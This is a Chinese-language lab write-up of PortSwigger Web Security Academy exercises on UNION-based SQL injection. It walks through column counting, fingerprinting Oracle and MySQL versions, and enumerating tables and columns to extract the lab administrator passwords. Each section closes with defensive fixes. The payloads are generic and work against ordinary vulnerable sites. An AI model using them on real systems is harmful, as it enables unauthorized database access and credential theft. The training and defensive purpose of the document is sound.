# UNION 联合查询注入：数据库指纹探测

**测试平台**：PortSwigger Web Security Academy

**靶场难度**：APPRENTICE (初级)

**测试时间**：2026年12月

**测试工具**：浏览器、Burp Suite

## 实验 1：查询 Oracle 数据库类型和版本 (Lab 3)

### 1.1 漏洞描述

电商网站的商品分类参数 `category` 存在 SQL 注入漏洞。本次测试的目标是利用 `UNION SELECT` 联合查询，探测后端 Oracle 数据库的类型和版本信息，为后续更深度的利用（如查找特定 CVE）提供情报。

### 1.2 复现步骤

1. 访问靶场，点击任意分类（如 `Corporate+gifts`），确认 URL 包含 `category=Corporate+gifts`。
2. **判断列数**：使用 `ORDER BY` 测试。
   - 输入 `category=Corporate+gifts' ORDER BY 2--`，页面正常。
   - 输入 `category=Corporate+gifts' ORDER BY 3--`，页面报错，确认原查询共包含 **2 列**。
     ![Oracle判断列数](../images/Oracle-test1.png)
     ![Oracle判断列数](../images/Oracle-test2.png)
3. **构造 Payload**：因为原查询是 2 列，且 Oracle 数据库的 `UNION SELECT` 必须指定表名（通常用 `dual` 虚拟表），我们将版本信息查询放在第一列，第二列用 `NULL` 占位。
4. 将构造好的 Payload 发送，页面成功回显了 Oracle 数据库的版本号，靶场提示通关。

### 1.3 Payload 与原理分析

- **Payload**: `category=Corporate+gifts' UNION SELECT banner, NULL FROM v$version--`
- **原理解析**：
  - `UNION SELECT`：将我们的恶意查询结果拼接到原本的商品查询结果后。
  - `banner`：Oracle 数据库中 `v$version` 系统视图里存储版本号信息的列名。
  - `FROM v$version`：Oracle 存放系统版本信息的动态性能视图。
  - `NULL`：用于占位第二列，以匹配原查询的列数，同时避免数据类型不匹配报错。
  - `--`：注释掉原 SQL 语句后面的单引号。

### 1.4 通关截图

![Oracle测试通过](../images/Oracle-success.png)

---

## 实验 2：查询 MySQL 数据库类型和版本 (Lab 4)

### 2.1 漏洞描述

同样的 `category` 参数存在 SQL 注入。目标同样是获取数据库版本号，但本次后端环境为 MySQL。

### 2.2 复现步骤

1. 同样使用 `ORDER BY 2--` 确认原查询为 2 列。
   ![MySql判断列数](../images/MySql-test1.png)
   ![MySql判断列数](../images/MySql-test2.png)
2. **实战踩坑记录**：最初尝试在浏览器地址栏使用 `#` 作为注释符 `category=Pets' UNION SELECT @@version, NULL#`，但页面返回 `500 Internal Server Error`。
3. **原因排查**：在浏览器地址栏中，`#` 会被识别为锚点（Fragment），导致其后的内容不会发送给服务器。同时浏览器还容易对空格进行 URL 编码。
4. **绕过方案**：将注释符改为 `--+`（两个减号加一个加号），成功发送请求并回显版本号。

### 2.3 Payload 与原理分析

- **Payload**: `category=Pets' UNION SELECT @@version, NULL--+`
- **原理解析**：
  - `@@version`：MySQL 系统内置的全局变量，直接返回数据库版本字符串（如 `8.0.42...`）。
  - `NULL`：占位第二列。
  - `--+`：绕过浏览器转义的有效注释符组合。

### 2.4 通关截图

![MySql测试通过](../images/MySql-success.png)

![MySql测试结果](../images/MySql-result.png)

## 🛡️ 开发者视角：修复建议

针对 UNION 联合查询注入，修复方案与基础 SQL 注入一致，核心在于：

1. **参数化查询（预编译）**：这是防御 SQL 注入的“绝对护城河”。无论攻击者输入什么 `UNION SELECT`，数据库只会将其视为普通的字符串进行匹配，绝不会当作 SQL 指令执行。
2. **隐藏错误信息**：如 Lab 4 中遇到的 500 报错，攻击者正是通过“是否报错”来推断列数。生产环境应统一配置全局异常处理，向前端展示友好的错误提示，将详细的 SQL 错误记录到后端日志中。
3. **最小权限原则**：连接数据库的 Web 账号不应有权限访问 `v$version`（Oracle）或 `information_schema`（MySQL）等高权限系统库/视图。

---



# UNION 联合查询注入：脱库实战

**测试平台**：PortSwigger Web Security Academy

**靶场难度**：APPRENTICE (初级)

**测试时间**：2026年12月

**测试工具**：浏览器、Burp Suite

## 实验 1：非 Oracle 数据库（MySQL）脱库

### 1.1 漏洞描述

电商网站的商品分类参数 `category` 存在 UNION 注入。本次测试的目标是通过注入，查询数据库的元数据表 `information_schema`，逐步获取表名、列名，最终提取出管理员账号密码并登录。

### 1.2 复现步骤

1. **确认列数**：使用 `category=Pets' ORDER BY 2-- ` 页面正常，使用 `ORDER BY 3-- ` 报错，确认原查询为 2 列。

![确认列数1](../images/lab5-mysql-column-amount1.png)
![确认列数2](../images/lab5-mysql-column-amount2.png)

3. **查表名**：

   - Payload: `category=Pets' UNION SELECT table_name, NULL FROM information_schema.tables-- `
   - 结果：在页面回显中寻找到了可疑表名 `users_qcfuon`。

   ![查询表名](../images/lab5-mysql-tableName1.png)

![获取表名](../images/lab5-mysql-tableName2.png)
5. **查列名**：

- Payload: `category=Pets' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name = 'users_qcfuon'-- `
- 结果：找到账号列 `username_zwdmvo` 和密码列 `password_ogbhwg`。   ![查询列名](../images/lab5-mysql-columnName1.png)![获取列名](../images/lab5-mysql-columnName2.png)
  6. **捞取数据**：

- Payload: `category=Pets' UNION SELECT username_zwdmvo, password_ogbhwg FROM users_qcfuon-- `
- 结果：成功获取 `administrator` / `9i7h97nk1yksok0sogqo`。   ![获取数据1](../images/lab5-mysql-data1.png)![获取数据2](../images/lab5-mysql-data2.png)
  7. **通关**：使用该账号密码在 `My account` 登录，靶场提示 Solved。

### 1.3 通关截图

![通关](../images/lab5-mysql-solved.png)



## 实验 2：Oracle 数据库脱库

### 2.1 漏洞描述

同样的注入点，但后端数据库为 Oracle。Oracle 的元数据表与 MySQL 完全不同，需使用 `all_tables` 和 `all_tab_columns`。

### 2.2 复现步骤

1. **确认列数**：使用 `ORDER BY 2--` 确认原查询为 2 列。
   ![查询列数](../images/lab6-oracle-column-amount1.png)
   ![查询列数](../images/lab6-oracle-column-amount2.png)

2. **查表名**：

   - Payload: `category=Pets' UNION SELECT table_name, NULL FROM all_tables-- `
   - 结果：在回显中找到表名 `USERS_LKMKCM`（注意：Oracle 默认表名为大写）。
     ![查询表名](../images/lab6-oracle-tableName1.png)
     ![获取表名](../images/lab6-oracle-tableName2.png)

3. **查列名**：

   - Payload: `category=Pets' UNION SELECT column_name, NULL FROM all_tab_columns WHERE table_name = 'USERS_LKMKCM'-- `
   - 结果：找到 `USERNAME_RRXJGB` 和 `PASSWORD_JZXEXQ`。

   ![查询列名](../images/lab6-oracle-columnName1.png)

![获取列名](../images/lab6-oracle-columnName2.png)
8. **捞取数据**：

- Payload: `category=Pets' UNION SELECT USERNAME_RRXJGB, PASSWORD_JZXEXQ FROM USERS_LKMKCM-- `
- 结果：成功获取 `administrator` / `emdfhch31fmc9ayxqna`。   ![获取数据](../images/lab6-oracle-data1.png)![获取数据](../images/lab6-oracle-data2.png)
  9. **通关**：登录成功，靶场提示 Solved。

### 2.3 通关截图

![通关](../images/lab6-oracle-solved.png)

## 🛡️ 开发者视角：修复与防御建议

作为有开发经验的测试人员，针对 UNION 脱库，提出以下进阶修复建议：

1. **绝对的护城河：预编译（PreparedStatement）**
   - 任何用户输入的数据，只要经过预编译处理，数据库只会将其视为字符串匹配，而不会解析其中的 `UNION SELECT` 等 SQL 语法。
2. **数据库最小权限隔离（极其重要）**
   - 为什么攻击者能查 `information_schema` 或 `all_tables`？因为连接数据库的 Web 账号权限太高了！
   - **最佳实践**：Web 应用连接数据库的账号，只应该拥有特定业务表（如 `products`、`orders`）的 `SELECT/INSERT/UPDATE` 权限，**必须回收对系统元数据表（如 `information_schema`、`mysql` 库）的访问权限**。这样即便发生注入，攻击者也查不到表名。
3. **关闭详细报错信息**
   - 不要将数据库底层的报错信息（如 `Internal Server Error` 包含的 SQL 语法错误）直接展示在前端，防止攻击者利用 `ORDER BY` 等技巧探测列数。







---

*声明：本记录仅供安全学习与交流使用。*
